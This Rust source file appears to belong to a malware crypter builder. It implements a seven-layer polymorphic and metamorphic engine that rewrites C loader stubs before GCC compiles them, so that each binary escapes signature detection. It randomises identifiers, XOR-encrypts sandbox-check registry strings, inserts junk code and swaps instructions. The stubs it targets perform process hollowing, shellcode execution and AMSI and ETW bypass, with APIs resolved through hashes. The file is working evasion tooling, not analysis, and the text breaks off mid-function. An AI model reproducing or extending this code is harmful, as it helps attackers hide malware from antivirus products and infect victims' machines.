//! Polymorphic + Metamorphic engine for crypter stub mutation.
//!
//! Transforms C source files after placeholder patching and before GCC
//! compilation so every build produces a structurally unique binary.
//!
//! 7 transformation layers applied in order:
//!   1. Identifier randomization (polymorphic)
//!   2. String literal encryption (polymorphic)
//!   3. Junk code insertion (polymorphic)
//!   4. Instruction substitution + patch byte obfuscation (metamorphic)
//!   5. Code block reordering (metamorphic)
//!   6. Opaque predicates (metamorphic)
//!   7. Compile-time flag variation (polymorphic)

use rand::seq::SliceRandom;
use rand::Rng;
use std::collections::HashMap;
use std::collections::HashSet;
use std::path::Path;
use tracing::info;

// ── Configuration ────────────────────────────────────────────────────

pub struct MutationConfig {
    pub rename_identifiers: bool,
    pub encrypt_strings: bool,
    pub insert_junk: bool,
    pub substitute_instructions: bool,
    pub reorder_blocks: bool,
    pub opaque_predicates: bool,
    pub vary_compiler_flags: bool,
}

impl Default for MutationConfig {
    fn default() -> Self {
        Self {
            rename_identifiers: true,
            encrypt_strings: true,
            insert_junk: true,
            substitute_instructions: true,
            reorder_blocks: true,
            opaque_predicates: true,
            vary_compiler_flags: true,
        }
    }
}

// ── Public API ───────────────────────────────────────────────────────

pub fn mutate_sources(work_dir: &Path, config: &MutationConfig) -> Result<Vec<String>, String> {
    let mut rng = rand::thread_rng();

    // Read .c and .h files EXCEPT decrypt_layer.c (multi-MB hex array, already unique)
    let mut sources: HashMap<String, String> = HashMap::new();
    for entry in std::fs::read_dir(work_dir).map_err(|e| format!("read work_dir: {}", e))? {
        let entry = entry.map_err(|e| format!("read entry: {}", e))?;
        let name = entry.file_name().to_string_lossy().to_string();
        if (name.ends_with(".c") || name.ends_with(".h")) && name != "decrypt_layer.c" {
            let content = std::fs::read_to_string(entry.path())
                .map_err(|e| format!("read {}: {}", name, e))?
                .replace("\r\n", "\n");
            sources.insert(name, content);
        }
    }
    info!(files = sources.len(), "POLY loaded files");

    // Layer 0: API hash patching (must happen before all other layers)
    patch_api_hashes(&mut sources, &mut rng);

    // Layer 5 first (uses original names for pattern matching)
    if config.reorder_blocks {
        for src in sources.values_mut() {
            reorder_evasion_calls(src, &mut rng);
        }
    }

    // Layer 1: Identifier randomization
    if config.rename_identifiers {
        rename_identifiers(&mut sources, &mut rng);
    }

    // Layer 2: String encryption (narrow + wide)
    if config.encrypt_strings {
        encrypt_strings(&mut sources, &mut rng);
        encrypt_wide_strings(&mut sources, &mut rng);
    }

    // Layer 3: Junk code insertion (skip .h files — file-scope junk is invalid C)
    if config.insert_junk {
        for (name, src) in sources.iter_mut() {
            if name.ends_with(".c") {
                insert_junk_code(src, &mut rng);
            }
        }
    }

    // Layer 4: Instruction substitution + patch byte obfuscation
    if config.substitute_instructions {
        for src in sources.values_mut() {
            substitute_instructions(src, &mut rng);
            obfuscate_patch_bytes(src, &mut rng);
        }
    }

    // Layer 6: Opaque predicates (skip .h files — scope issues at file level)
    if config.opaque_predicates {
        for (name, src) in sources.iter_mut() {
            if name.ends_with(".c") {
                insert_opaque_predicates(src, &mut rng);
            }
        }
    }

    // Write all sources back
    for (name, content) in &sources {
        std::fs::write(work_dir.join(name), content)
            .map_err(|e| format!("write {}: {}", name, e))?;
    }

    // Layer 7: Compiler flag variation
    let extra_flags = if config.vary_compiler_flags {
        vary_compiler_flags(&mut rng)
    } else {
        vec![]
    };

    info!(files = sources.len(), flags = extra_flags.len(), "POLY mutations applied");
    Ok(extra_flags)
}

// ── Layer 0: API Hash Patching ───────────────────────────────────────

/// Module names for DJB2 hash computation (hashed as lowercased wide chars).
const API_MODULES: &[(&str, &str)] = &[
    ("HASH_NTDLL",    "ntdll.dll"),
    ("HASH_KERNEL32", "kernel32.dll"),
    ("HASH_ADVAPI32", "advapi32.dll"),
    ("HASH_USER32",   "user32.dll"),
    ("HASH_AMSI",     "amsi.dll"),
];

/// Function names for DJB2 hash computation (hashed as exact-case ASCII).
const API_FUNCTIONS: &[(&str, &str)] = &[
    // ntdll
    ("HASH_NtUnmapViewOfSection",      "NtUnmapViewOfSection"),
    ("HASH_NtQueryInformationProcess",  "NtQueryInformationProcess"),
    // kernel32
    ("HASH_LoadLibraryA",              "LoadLibraryA"),
    ("HASH_CreateProcessW",            "CreateProcessW"),
    ("HASH_GetThreadContext",          "GetThreadContext"),
    ("HASH_SetThreadContext",          "SetThreadContext"),
    ("HASH_ResumeThread",              "ResumeThread"),
    ("HASH_TerminateProcess",          "TerminateProcess"),
    ("HASH_ReadProcessMemory",         "ReadProcessMemory"),
    ("HASH_WriteProcessMemory",        "WriteProcessMemory"),
    ("HASH_VirtualAllocEx",            "VirtualAllocEx"),
    ("HASH_VirtualAlloc",              "VirtualAlloc"),
    ("HASH_VirtualProtect",            "VirtualProtect"),
    ("HASH_VirtualFree",               "VirtualFree"),
    ("HASH_CreateThread",              "CreateThread"),
    ("HASH_WaitForSingleObject",       "WaitForSingleObject"),
    ("HASH_CloseHandle",               "CloseHandle"),
    ("HASH_ExitProcess",               "ExitProcess"),
    ("HASH_Sleep",                     "Sleep"),
    ("HASH_GetTickCount64",            "GetTickCount64"),
    ("HASH_GlobalMemoryStatusEx",      "GlobalMemoryStatusEx"),
    ("HASH_GetSystemInfo",             "GetSystemInfo"),
    ("HASH_IsDebuggerPresent",         "IsDebuggerPresent"),
    ("HASH_GetCurrentProcess",         "GetCurrentProcess"),
    ("HASH_QueryPerformanceFrequency", "QueryPerformanceFrequency"),
    ("HASH_QueryPerformanceCounter",   "QueryPerformanceCounter"),
    ("HASH_GetSystemDirectoryA",       "GetSystemDirectoryA"),
    ("HASH_lstrcatA",                  "lstrcatA"),
    ("HASH_CreateFileA",               "CreateFileA"),
    ("HASH_GetFileSize",               "GetFileSize"),
    ("HASH_CreateFileMappingA",        "CreateFileMappingA"),
    ("HASH_MapViewOfFile",             "MapViewOfFile"),
    ("HASH_UnmapViewOfFile",           "UnmapViewOfFile"),
    // advapi32
    ("HASH_RegOpenKeyExA",             "RegOpenKeyExA"),
    ("HASH_RegCloseKey",               "RegCloseKey"),
    // user32
    ("HASH_GetCursorPos",              "GetCursorPos"),
    // fiber APIs (kernel32)
    ("HASH_ConvertThreadToFiber",      "ConvertThreadToFiber"),
    ("HASH_CreateFiber",               "CreateFiber"),
    ("HASH_SwitchToFiber",             "SwitchToFiber"),
    ("HASH_DeleteFiber",               "DeleteFiber"),
    ("HASH_FlushInstructionCache",     "FlushInstructionCache"),
    // lazy-resolved (not in ApiTable struct, but need hash constants)
    ("HASH_EtwEventWrite",             "EtwEventWrite"),
    ("HASH_AmsiOpenSession",           "AmsiOpenSession"),
];

/// DJB2 hash for module names (lowercased, matching PEB wide-char iteration).
fn djb2_hash_module(seed: u32, name: &str) -> u32 {
    let mut hash = seed;
    for c in name.chars() {
        let lower = c.to_ascii_lowercase() as u32;
        hash = hash.wrapping_mul(33).wrapping_add(lower);
    }
    hash
}

/// DJB2 hash for function names (exact case ASCII, matching PE export names).
fn djb2_hash_func(seed: u32, name: &str) -> u32 {
    let mut hash = seed;
    for &b in name.as_bytes() {
        hash = hash.wrapping_mul(33).wrapping_add(b as u32);
    }
    hash
}

/// Generate random DJB2 seed, compute all hashes, check for collisions,
/// and patch placeholder values in all source files.
fn patch_api_hashes(sources: &mut HashMap<String, String>, rng: &mut impl Rng) {
    let (seed, mod_hashes, fn_hashes) = loop {
        let seed: u32 = rng.gen();
        if seed == 0xDEADBEEF { continue; }

        let mod_hashes: Vec<u32> = API_MODULES.iter()
            .map(|(_, name)| djb2_hash_module(seed, name))
            .collect();
        let fn_hashes: Vec<u32> = API_FUNCTIONS.iter()
            .map(|(_, name)| djb2_hash_func(seed, name))
            .collect();

        // Collision detection: all hashes must be unique and not equal to placeholder
        let mut seen = HashSet::new();
        let mut ok = true;
        for &h in mod_hashes.iter().chain(fn_hashes.iter()) {
            if h == 0xDEADBEEF || !seen.insert(h) {
                ok = false;
                break;
            }
        }
        if ok {
            break (seed, mod_hashes, fn_hashes);
        }
    };

    info!(seed = format!("0x{:08X}", seed), "POLY API hash seed generated");

    // Patch all source files
    for src in sources.values_mut() {
        // Patch seed
        *src = src.replace(
            "#define API_HASH_SEED 0xDEADBEEF",
            &format!("#define API_HASH_SEED 0x{:08X}", seed),
        );

        // Patch module hashes
        for (i, (define_name, _)) in API_MODULES.iter().enumerate() {
            *src = src.replace(
                &format!("#define {} 0xDEADBEEF", define_name),
                &format!("#define {} 0x{:08X}", define_name, mod_hashes[i]),
            );
        }

        // Patch function hashes
        for (i, (define_name, _)) in API_FUNCTIONS.iter().enumerate() {
            *src = src.replace(
                &format!("#define {} 0xDEADBEEF", define_name),
                &format!("#define {} 0x{:08X}", define_name, fn_hashes[i]),
            );
        }
    }
}

// ── Helpers ──────────────────────────────────────────────────────────

fn random_ident(rng: &mut impl Rng) -> String {
    let len = rng.gen_range(8..=12);
    let mut s = String::with_capacity(len + 1);
    s.push('_');
    s.push((b'a' + rng.gen_range(0..26)) as char);
    for _ in 2..=len {
        if rng.gen_bool(0.7) {
            s.push((b'a' + rng.gen_range(0..26)) as char);
        } else {
            s.push((b'0' + rng.gen_range(0..10)) as char);
        }
    }
    s
}

fn unique_ident(rng: &mut impl Rng, existing: &[String]) -> String {
    loop {
        let id = random_ident(rng);
        if !existing.iter().any(|v| v == &id) {
            return id;
        }
    }
}

fn is_ident_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

/// Check if a line ends with a continuation operator (=, comma, logical/binary op, etc.)
/// indicating the next line is NOT a standalone statement.
fn is_continuation_line(line: &str) -> bool {
    let t = line.trim();
    t.ends_with('=')
        || t.ends_with(',')
        || t.ends_with("&&")
        || t.ends_with("||")
        || t.ends_with('+')
        || t.ends_with('-')
        || t.ends_with('\\')
        || t.ends_with('(')
}

/// Escape a runtime string value to its C source representation.
/// `\` → `\\`, etc.
fn to_c_literal(s: &str) -> String {
    s.replace('\\', "\\\\")
}

/// Find byte offset right after the last #include / #pragma line.
/// Only tracks the include block at the top of the file — stops once we see
/// a non-preprocessor, non-comment, non-empty line (i.e., actual code).
fn find_after_includes(src: &str) -> usize {
    let mut last_end = 0;
    let mut offset = 0;
    for line in src.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with("#include") || trimmed.starts_with("#pragma") {
            last_end = offset + line.len() + 1;
        } else if !trimmed.is_empty()
            && !trimmed.starts_with("//")
            && !trimmed.starts_with("/*")
            && !trimmed.starts_with("*")
            && !trimmed.starts_with('#')
        {
            // Hit actual code — stop scanning so we don't match
            // #ifdef _WIN64 or similar directives inside function bodies.
            break;
        }
        offset += line.len() + 1;
    }
    last_end.min(src.len())
}

/// Count unclosed parentheses on a line (skips strings/chars/comments).
/// Returns net open parens (positive = unclosed parens remain open).
fn count_open_parens(line: &str) -> i32 {
    let mut depth = 0i32;
    let bytes = line.as_bytes();
    let mut i = 0;
    let mut in_string = false;
    let mut in_char = false;
    while i < bytes.len() {
        if in_string {
            if bytes[i] == b'\\' && i + 1 < bytes.len() { i += 2; continue; }
            if bytes[i] == b'"' { in_string = false; }
        } else if in_char {
            if bytes[i] == b'\\' && i + 1 < bytes.len() { i += 2; continue; }
            if bytes[i] == b'\'' { in_char = false; }
        } else {
            if bytes[i] == b'"' { in_string = true; }
            else if bytes[i] == b'\'' { in_char = true; }
            else if bytes[i] == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'/' { break; }
            else if bytes[i] == b'(' { depth += 1; }
            else if bytes[i] == b')' { depth -= 1; }
        }
        i += 1;
    }
    depth
}

/// Detect if a brace-depth transition 0→≥1 on this line represents a function body.
fn is_function_body_open(trimmed: &str) -> bool {
    if !trimmed.ends_with('{') {
        return false;
    }
    // Struct / enum / typedef / array / static const data — NOT a function body
    if trimmed.starts_with("typedef")
        || trimmed.starts_with("enum")
        || (trimmed.starts_with("static const") && !trimmed.contains('('))
        || (trimmed.starts_with("const ") && !trimmed.contains('('))
        || (trimmed.contains("[]") && trimmed.contains('='))
    {
        return false;
    }
    true
}

/// Count brace opens/closes on a line, skipping strings and comments.
fn count_braces(line: &str) -> (i32, i32) {
    let mut opens = 0i32;
    let mut closes = 0i32;
    let bytes = line.as_bytes();
    let mut i = 0;
    let mut in_string = false;
    let mut in_char = false;
    while i < bytes.len() {
        if in_string {
            if bytes[i] == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if bytes[i] == b'"' {
                in_string = false;
            }
        } else if in_char {
            if bytes[i] == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if bytes[i] == b'\'' {
                in_char = false;
            }
        } else {
            if bytes[i] == b'"' {
                in_string = true;
            } else if bytes[i] == b'\'' {
                in_char = true;
            } else if bytes[i] == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
                break; // rest is comment
            } else if bytes[i] == b'{' {
                opens += 1;
            } else if bytes[i] == b'}' {
                closes += 1;
            }
        }
        i += 1;
    }
    (opens, closes)
}

// ── Layer 1: Identifier Randomization ────────────────────────────────

/// Identifiers to rename. Excludes decrypt_payload/xor_decrypt/aes_decrypt
/// (defined in decrypt_layer.c which is excluded from polymorph).
const RENAME_TARGETS: &[&str] = &[
    "secure_wipe",
    "runpe_execute",
    "shellcode_execute",
    "evasion_anti_sandbox_init",
    "evasion_anti_debug_init",
    "evasion_unhook_init",
    "evasion_amsi_init",
    "evasion_etw_init",
    "evasion_sleep_init",
    "evasion_init_all",
    "exit_if_sandbox",
    "exit_if_debugged",
    "check_sleep_timing",
    "check_ram",
    "check_cpu_count",
    "check_cursor_movement",
    "check_vm_registry",
    "check_is_debugger_present",
    "check_debug_port",
    "check_timing",
    "check_nt_global_flag",
    "SLEEP_SECONDS",
    "TARGET_PROCESS",
    "api_resolve_init",
    "api_resolve_func",
    "g_api",
    "peb_get_module",
    "peb_get_proc",
    "resolve_api",
    "djb2_hash_wide_lower",
    "djb2_hash_ascii",
    "ApiTable",
    "AR_LDR_DATA_TABLE_ENTRY",
    "PAR_LDR_DATA_TABLE_ENTRY",
    "AR_PEB_LDR_DATA",
    "PAR_PEB_LDR_DATA",
    "AR_PEB",
    "PAR_PEB",
    "reflective_execute",
    "map_pe_sections",
    "process_relocations",
    "resolve_pe_imports",
    "section_protection",
    "fiber_entry",
    "FiberContext",
    "derive_key",
    "key_mask",
    "xor_key_enc",
    "aes_key_enc",
    "aes_iv_enc",
];

fn rename_identifiers(sources: &mut HashMap<String, String>, rng: &mut impl Rng) {
    // Build shared rename map (consistent across all files)
    let mut replacements: Vec<String> = Vec::new();
    let renames: Vec<(&str, String)> = RENAME_TARGETS
        .iter()
        .map(|&name| {
            let new = unique_ident(rng, &replacements);
            replacements.push(new.clone());
            (name, new)
        })
        .collect();

    for src in sources.values_mut() {
        *src = rename_single_pass(src, &renames);
    }
}

/// Single-pass identifier replacement. Scans the source once, tokenizes
/// identifiers, and replaces matches. Skips strings and comments.
fn rename_single_pass(src: &str, renames: &[(&str, String)]) -> String {
    let bytes = src.as_bytes();
    let mut result = String::with_capacity(src.len());
    let mut i = 0;

    while i < bytes.len() {
        // Skip string literals
        if bytes[i] == b'"' {
            result.push('"');
            i += 1;
            while i < bytes.len() && bytes[i] != b'"' {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    result.push(bytes[i] as char);
                    result.push(bytes[i + 1] as char);
                    i += 2;
                } else {
                    result.push(bytes[i] as char);
                    i += 1;
                }
            }
            if i < bytes.len() {
                result.push('"');
                i += 1;
            }
            continue;
        }

        // Skip char literals
        if bytes[i] == b'\'' {
            result.push('\'');
            i += 1;
            while i < bytes.len() && bytes[i] != b'\'' {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    result.push(bytes[i] as char);
                    result.push(bytes[i + 1] as char);
                    i += 2;
                } else {
                    result.push(bytes[i] as char);
                    i += 1;
                }
            }
            if i < bytes.len() {
                result.push('\'');
                i += 1;
            }
            continue;
        }

        // Skip line comments
        if bytes[i] == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
            while i < bytes.len() && bytes[i] != b'\n' {
                result.push(bytes[i] as char);
                i += 1;
            }
            continue;
        }

        // Skip block comments
        if bytes[i] == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
            result.push('/');
            result.push('*');
            i += 2;
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                result.push(bytes[i] as char);
                i += 1;
            }
            if i + 1 < bytes.len() {
                result.push('*');
                result.push('/');
                i += 2;
            }
            continue;
        }

        // Identifier token
        if bytes[i] == b'_' || bytes[i].is_ascii_alphabetic() {
            let start = i;
            while i < bytes.len() && is_ident_char(bytes[i]) {
                i += 1;
            }
            let word = &src[start..i];
            let mut replaced = false;
            for (original, replacement) in renames {
                if word == *original {
                    result.push_str(replacement);
                    replaced = true;
                    break;
                }
            }
            if !replaced {
                result.push_str(word);
            }
            continue;
        }

        result.push(bytes[i] as char);
        i += 1;
    }

    result
}

// ── Layer 2: String Encryption ───────────────────────────────────────

/// Strings to encrypt. These are actual runtime values — backslashes are
/// real backslashes (not C escape sequences).
const ENCRYPTABLE_STRINGS: &[&str] = &[
    "amsi.dll",
    "advapi32.dll",
    "user32.dll",
    "\\ntdll.dll",
    "SOFTWARE\\Oracle\\VirtualBox Guest Additions",
    "SOFTWARE\\VMware, Inc.\\VMware Tools",
    "SYSTEM\\CurrentControlSet\\Services\\VBoxGuest",
    "SYSTEM\\CurrentControlSet\\Services\\VBoxMouse",
    "SYSTEM\\CurrentControlSet\\Services\\VBoxSF",
    "SYSTEM\\CurrentControlSet\\Services\\vmci",
    "SYSTEM\\CurrentControlSet\\Services\\vmhgfs",
    "SYSTEM\\CurrentControlSet\\Services\\QEMU",
];

fn encrypt_strings(sources: &mut HashMap<String, String>, rng: &mut impl Rng) {
    let keys: Vec<String> = sources
        .keys()
        .filter(|k| k.ends_with(".c"))
        .cloned()
        .collect();

    for file_key in &keys {
        let src = match sources.get(file_key) {
            Some(s) => s.clone(),
            None => continue,
        };

        // Find which strings appear in this file
        let mut found: Vec<(&str, u8, String, String)> = Vec::new(); // (actual_value, xor_key, enc_var, dec_buf)
        let mut counter = 0u32;

        for &target in ENCRYPTABLE_STRINGS {
            let c_literal = format!("\"{}\"", to_c_literal(target));
            if src.contains(&c_literal) {
                let key: u8 = rng.gen_range(0x01..=0xFF);
                let enc_var = format!("_es{}", counter);
                let dec_buf = format!("_ds{}", counter);
                found.push((target, key, enc_var, dec_buf));
                counter += 1;
            }
        }

        if found.is_empty() {
            continue;
        }

        // Build file-scope declarations: encrypted arrays + decoded buffers
        let mut decls = String::new();
        let mut decode_body = String::new();
        let init_fn = random_ident(rng);

        for (actual_value, key, enc_var, dec_buf) in &found {
            let bytes = actual_value.as_bytes();
            let encrypted: Vec<String> =
                bytes.iter().map(|b| format!("0x{:02X}", b ^ key)).collect();

            decls.push_str(&format!(
                "static unsigned char {}[]={{{}}};\n",
                enc_var,
                encrypted.join(",")
            ));
            decls.push_str(&format!("static char {}[{}];\n", dec_buf, bytes.len() + 1));

            decode_body.push_str(&format!(
                "  {{unsigned char _k=0x{:02X};for(unsigned _i=0;_i<{};_i++) \
                 {}[_i]=(char)({}[_i]^_k);{}[{}]=0;}}\n",
                key,
                bytes.len(),
                dec_buf,
                enc_var,
                dec_buf,
                bytes.len()
            ));
        }

        // Build lazy-init decode function
        let init_fn_code = format!(
            "static void {}(void){{static int _d=0;if(_d)return;_d=1;\n{}}}\n",
            init_fn, decode_body
        );

        // Inject after includes
        let inject_pos = find_after_includes(&src);
        let mut new_src =
            String::with_capacity(src.len() + decls.len() + init_fn_code.len() + 512);
        new_src.push_str(&src[..inject_pos]);
        new_src.push('\n');
        new_src.push_str(&decls);
        new_src.push_str(&init_fn_code);
        new_src.push_str(&src[inject_pos..]);

        // Replace string literals with decoded buffer names
        for (actual_value, _, _, dec_buf) in &found {
            let c_literal = format!("\"{}\"", to_c_literal(actual_value));
            new_src = new_src.replace(&c_literal, dec_buf);
        }

        // Inject init call at the start of each function body
        new_src = inject_init_calls(&new_src, &init_fn);

        sources.insert(file_key.clone(), new_src);
    }
}

/// Insert `init_fn();` as the first statement in every function body.
fn inject_init_calls(src: &str, init_fn: &str) -> String {
    let call = format!("    {}();\n", init_fn);
    let mut result = String::with_capacity(src.len() + 512);
    let mut brace_depth: i32 = 0;

    for line in src.lines() {
        let trimmed = line.trim();
        let old_depth = brace_depth;
        let (opens, closes) = count_braces(trimmed);
        brace_depth += opens - closes;

        result.push_str(line);
        result.push('\n');

        // Inject after function body opening brace
        if old_depth == 0 && brace_depth >= 1 && is_function_body_open(trimmed) {
            result.push_str(&call);
        }
    }

    result
}

/// Parse a C wide-string literal body (the part between L"...") into u16 codepoints.
fn parse_c_wstring(s: &str) -> Vec<u16> {
    let mut result = Vec::new();
    let bytes = s.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'\\' && i + 1 < bytes.len() {
            match bytes[i + 1] {
                b'\\' => { result.push(b'\\' as u16); i += 2; }
                b'n'  => { result.push(b'\n' as u16); i += 2; }
                b'r'  => { result.push(b'\r' as u16); i += 2; }
                b't'  => { result.push(b'\t' as u16); i += 2; }
                b'"'  => { result.push(b'"'  as u16); i += 2; }
                b'0'  => { result.push(0u16);          i += 2; }
                _     => { result.push(bytes[i + 1] as u16); i += 2; }
            }
        } else {
            result.push(bytes[i] as u16);
            i += 1;
        }
    }
    result
}

/// Encrypt wide (wchar_t) string literals — specifically the TARGET_PROCESS
/// path in runpe_stub.c which appears as plaintext UTF-16 in the binary.
fn encrypt_wide_strings(sources: &mut HashMap<String, String>, rng: &mut impl Rng) {
    let key_name = "runpe_stub.c";
    let src = match sources.get(key_name) {
        Some(s) => s.clone(),
        None => return,
    };

    // Find: static const wchar_t VARNAME[] = L"...";
    let prefix = "static const wchar_t ";
    let Some(decl_start) = src.find(prefix) else { return };
    let after_prefix = decl_start + prefix.len();

    let Some(bracket_off) = src[after_prefix..].find("[] = L\"") else { return };
    let var_name = src[after_prefix..after_prefix + bracket_off].to_string();

    let str_start = after_prefix + bracket_off + "[] = L\"".len();
    let Some(str_end_off) = src[str_start..].find("\";") else { return };
    let wide_content = src[str_start..str_start + str_end_off].to_string();

    let chars = parse_c_wstring(&wide_content);
    if chars.is_empty() { return; }

    // Random 16-bit XOR key
    let xor_key: u16 = rng.gen_range(0x0001..=0xFFFFu16);

    let encrypted: Vec<String> = chars.iter()
        .map(|&c| format!("0x{:04X}", c ^ xor_key))
        .collect();

    let enc_var = format!("_ew{}", rng.gen_range(100..9999u32));
    let dec_fn = random_ident(rng);
    let len = chars.len();

    // Replace original declaration with encrypted array + decoded buffer + decode fn
    let orig_line_end = str_start + str_end_off + "\";".len();
    let orig_decl = &src[decl_start..orig_line_end];

    let replacement = format!(
        "static uint16_t {enc_var}[]={{{enc_data}}};\n\
         static wchar_t {var}[{buf_len}];\n\
         static void {dec_fn}(void){{static int _d=0;if(_d)return;_d=1;\
         for(int _i=0;_i<{len};_i++){var}[_i]=(wchar_t)({enc_var}[_i]^0x{key:04X});\
         {var}[{len}]=0;}}\n",
        enc_var = enc_var,
        enc_data = encrypted.join(","),
        var = var_name,
        buf_len = len + 1,
        dec_fn = dec_fn,
        len = len,
        key = xor_key,
    );

    let mut new_src = src.replace(orig_decl, &replacement);

    // Inject decode call at start of function bodies
    new_src = inject_init_calls(&new_src, &dec_fn);

    sources.insert(key_name.to_string(), new_src);
}

// ── Layer 3: Junk Code Insertion ─────────────────────────────────────

fn generate_junk(idx: usize, rng: &mut impl Rng) -> String {
    let v = format!("_j{}{}", (b'a' + (idx as u8 % 26)) as char, rng.gen_range(100..9999u32));
    match idx % 12 {
        0 => format!("    {{volatile DWORD {}=GetTickCount();(void){};}}",v,v),
        1 => {
            let a: u32 = rng.gen();
            let b: u32 = rng.gen();
            format!("    {{int {}=(0x{:08X}^0x{:08X});(void){};}}",v,a,b,v)
        }
        2 => "    if(GetCurrentProcessId()==0xFFFFFFFF){Sleep(0);}".into(),
        3 => {
            let sz = rng.gen_range(4..16u32);
            let m: u8 = rng.gen();
            format!("    {{volatile uint8_t {v}[{sz}];for(int _i=0;_i<{sz};_i++){v}[_i]=(uint8_t)(_i*0x{m:02X});(void){v};}}")
        }
        4 => format!("    {{LARGE_INTEGER {};QueryPerformanceCounter(&{});(void){};}}",v,v,v),
        5 => format!("    {{volatile DWORD {}=GetCurrentThreadId();(void){};}}",v,v),
        6 => {
            let val: u32 = rng.gen();
            format!("    {{volatile unsigned int {v}=0x{val:08X};{v}=({v}>>3)|({v}<<29);(void){v};}}")
        }
        7 => format!("    {{volatile DWORD {}=GetLastError();(void){};}}",v,v),
        8 => {
            let a: u16 = rng.gen();
            let b: u16 = rng.gen();
            format!("    {{volatile unsigned int {}={}*{};(void){};}}",v,a,b,v)
        }
        9 => format!("    {{volatile HANDLE {}=GetCurrentProcess();(void){};}}",v,v),
        10 => {
            let val: u32 = rng.gen();
            format!("    {{volatile DWORD {v}=0x{val:08X};{v}^=GetCurrentProcessId();(void){v};}}")
        }
        _ => format!("    {{SYSTEM_INFO {};GetSystemInfo(&{});(void){};}}",v,v,v),
    }
}

fn insert_junk_code(source: &mut String, rng: &mut impl Rng) {
    let lines: Vec<String> = source.lines().map(|l| l.to_string()).collect();
    let mut result: Vec<String> = Vec::with_capacity(lines.len() + 20);
    let num_junk = rng.gen_range(4..=10);

    // Find candidate lines inside function bodies
    let mut brace_depth: i32 = 0;
    let mut paren_depth: i32 = 0;
    let mut in_function = false;
    let mut candidates: Vec<usize> = Vec::new();

    for (i, line) in lines.iter().enumerate() {
        let trimmed = line.trim();
        let old_depth = brace_depth;
        let paren_before = paren_depth; // paren depth BEFORE this line
        let (opens, closes) = count_braces(trimmed);
        brace_depth += opens - closes;
        paren_depth += count_open_parens(trimmed);

        // Track function body entry/exit
        if old_depth == 0 && brace_depth >= 1 && is_function_body_open(trimmed) {
            in_function = true;
        }
        if in_function && brace_depth <= 0 {
            in_function = false;
        }

        // Candidate: inside function body, looks like a complete statement.
        // Only match lines ending with ';' (NOT '{') to avoid inserting junk
        // before function definitions or control-flow block opens.
        // Check paren_before (depth BEFORE this line) so we don't insert junk
        // between lines of a multi-line function call.
        // Also check that the previous line doesn't end with a continuation
        // operator (=, comma, etc.) which means this line is an RHS continuation.
        let prev_is_continuation = i > 0 && is_continuation_line(&lines[i - 1]);
        if in_function
            && brace_depth >= 1
            && paren_before == 0
            && !prev_is_continuation
            && old_depth >= 1  // skip the function opening line itself
            && !trimmed.is_empty()
            && !trimmed.starts_with("/*")
            && !trimmed.starts_with("*")
            && !trimmed.starts_with("//")
            && !trimmed.starts_with('#')
            && !trimmed.starts_with('}')
            && !trimmed.starts_with('{')
            && trimmed.ends_with(';')
            && trimmed.len() > 5
            && i > 0
        {
            candidates.push(i);
        }
    }

    candidates.shuffle(rng);
    let insert_set: Vec<usize> = candidates.into_iter().take(num_junk).collect();

    for (i, line) in lines.iter().enumerate() {
        if insert_set.contains(&i) {
            result.push(generate_junk(rng.gen_range(0..12), rng));
        }
        result.push(line.clone());
    }

    *source = result.join("\n");
}

// ── Layer 4: Instruction Substitution ────────────────────────────────

fn substitute_instructions(source: &mut String, rng: &mut impl Rng) {
    // Each substitution has ~50% chance per build

    if rng.gen_bool(0.5) {
        *source = source.replace(
            "return NULL;",
            "{ void *_r = NULL; return _r; }",
        );
    }

    if rng.gen_bool(0.5) {
        *source = source.replace("Sleep(0)", "WaitForSingleObject((HANDLE)(LONG_PTR)-2, 0)");
    }

    if rng.gen_bool(0.5) {
        *source = source.replace(
            "if (status == 0 && debug_port != 0)",
            "if (!(status != 0) && !(debug_port == 0))",
        );
    }

    if rng.gen_bool(0.5) {
        *source = source.replace(
            "for (uint32_t i = 0; i < len; i++) {\n        data[i] ^= key[i % key_len];\n    }",
            "{ uint32_t i = 0; while (i < len) { data[i] = data[i] ^ key[i % key_len]; i += 1; } }",
        );
    }

    // ExitProcess calls now go through g_api — use the prefixed pattern
    if rng.gen_bool(0.5) {
        *source = source.replace(
            "g_api.pExitProcess(0);",
            "{ UINT _ec = 0; g_api.pExitProcess(_ec); }",
        );
    }

    if rng.gen_bool(0.5) {
        *source = source.replace(
            "g_api.pSleep(0)",
            "g_api.pWaitForSingleObject((HANDLE)(LONG_PTR)-2, 0)",
        );
    }

    if rng.gen_bool(0.5) {
        *source = source.replace(
            "memcpy(mem, sc_data, sc_len);",
            "{ for(uint32_t _ci=0;_ci<sc_len;_ci++) ((uint8_t*)mem)[_ci]=((const uint8_t*)sc_data)[_ci]; }",
        );
    }

    if rng.gen_bool(0.5) {
        *source = source.replace(
            "ZeroMemory(&si, sizeof(si));",
            "{ volatile char *_zp = (volatile char*)&si; for(unsigned _zi=0;_zi<sizeof(si);_zi++) _zp[_zi]=0; }",
        );
    }

    if rng.gen_bool(0.5) {
        *source = source.replace(
            "ZeroMemory(&pi, sizeof(pi));",
            "{ volatile char *_zq = (volatile char*)&pi; for(unsigned _zi=0;_zi<sizeof(pi);_zi++) _zq[_zi]=0; }",
        );
    }

    if rng.gen_bool(0.5) {
        *source = source.replace(
            "while (len--) *p++ = 0;",
            "for (size_t _wi = 0; _wi < len; _wi++) p[_wi] = 0;",
        );
    }

    // Integer constant obfuscation (SilentObf-inspired)
    if rng.gen_bool(0.5) {
        *source = source.replace("< 900)", &format!("< ({}))", obfuscate_int(900, rng)));
    }
    if rng.gen_bool(0.5) {
        *source = source.replace(
            "< (2ULL * 1024 * 1024 * 1024)",
            &format!("< ((unsigned long long){} * 1024 * 1024 * 1024)", obfuscate_int(2, rng)),
        );
    }
    if rng.gen_bool(0.5) {
        *source = source.replace("< 2)", &format!("< {})", obfuscate_int(2, rng)));
    }
    if rng.gen_bool(0.5) {
